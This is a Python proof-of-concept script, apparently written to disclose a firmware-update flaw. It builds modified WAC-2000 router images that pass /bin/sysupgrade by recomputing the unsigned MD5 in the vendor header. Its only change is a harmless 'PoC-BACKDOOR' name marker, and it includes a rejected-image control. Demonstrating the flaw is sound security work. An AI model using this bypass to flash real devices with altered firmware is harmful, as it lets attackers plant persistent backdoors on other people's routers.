#!/usr/bin/env python3
"""Build attacker-modified WAC-2000 firmware images that pass /bin/sysupgrade (stdlib only).

Image layout (48-byte vendor header + uImage):
  0x00  "QQ\xff\xff"          magic checked by sysupgrade (strncmp(buf,"QQ",2))
  0x04  "MT7621\0\0"          SoC tag   (strncmp(buf+4,"MT7621",8))
  0x0c  u32 BE  payload length (must be <= max size of the selected partition)
  0x10  16 bytes  MD5(payload) -- the ONLY integrity check; stored in the same
                                   attacker-controlled header as the payload
  0x20  ASCII digit of the target MTD partition ('3' = kernel + initramfs)
  0x30  uImage header (64 bytes, big-endian) followed by the LZMA kernel image

The modification is a marker in the uImage "Image Name" field (bytes 0x38.. of the
uImage header).  The name is free-form, so the image stays structurally valid; the
uImage header CRC is recomputed to keep it a well-formed uImage.  Nothing else changes.

Usage:
  make_poc_image.py <official.ubin> <out_accepted.bin>      MD5 recomputed  -> accepted
  make_poc_image.py <official.ubin> <out_rejected.bin> --keep-md5   original MD5 -> rejected
"""
import hashlib
import struct
import sys
import zlib

MARKER = b"PoC-BACKDOOR-MARKER-B11-25"


def build(src, keep_md5=False):
    d = bytearray(src)
    if d[:2] != b"QQ" or d[4:12] != b"MT7621\x00\x00" or d[0x20:0x21] != b"3":
        sys.exit("unexpected image header")
    u = memoryview(d)[0x30:0x70]
    magic, hcrc, _t, size, load, ep, dcrc = struct.unpack(">7I", u[:28])
    if magic != 0x27051956:
        sys.exit("not a uImage")
    print("uImage: load=0x%08x ep=0x%08x data size=%d data crc=0x%08x" % (load, ep, size, dcrc))
    print("original name : %r" % bytes(u[32:64]).rstrip(b"\0"))
    # 1) attacker-controlled change in the payload
    d[0x30 + 32:0x30 + 64] = MARKER.ljust(32, b"\0")
    print("new name      : %r" % MARKER)
    # 2) keep the uImage well-formed: header CRC over the 64-byte header with hcrc = 0
    d[0x34:0x38] = b"\0" * 4
    d[0x34:0x38] = struct.pack(">I", zlib.crc32(bytes(d[0x30:0x70])) & 0xFFFFFFFF)
    payload = bytes(d[0x30:])
    old_md5 = bytes(d[0x10:0x20])
    new_md5 = hashlib.md5(payload).digest()
    d[0x0C:0x10] = struct.pack(">I", len(payload))
    if not keep_md5:
        d[0x10:0x20] = new_md5          # the only thing the device verifies
    print("payload bytes : %d" % len(payload))
    print("header MD5    : %s (%s)" % (bytes(d[0x10:0x20]).hex(), "kept from official image" if keep_md5 else "recomputed over modified payload"))
    print("md5(payload)  : %s" % new_md5.hex())
    return bytes(d)


if __name__ == "__main__":
    args = [a for a in sys.argv[1:] if not a.startswith("--")]
    if len(args) != 2:
        sys.exit(__doc__)
    data = open(args[0], "rb").read()
    out = build(data, keep_md5="--keep-md5" in sys.argv)
    open(args[1], "wb").write(out)
    print("wrote %s (%d bytes)" % (args[1], len(out)))
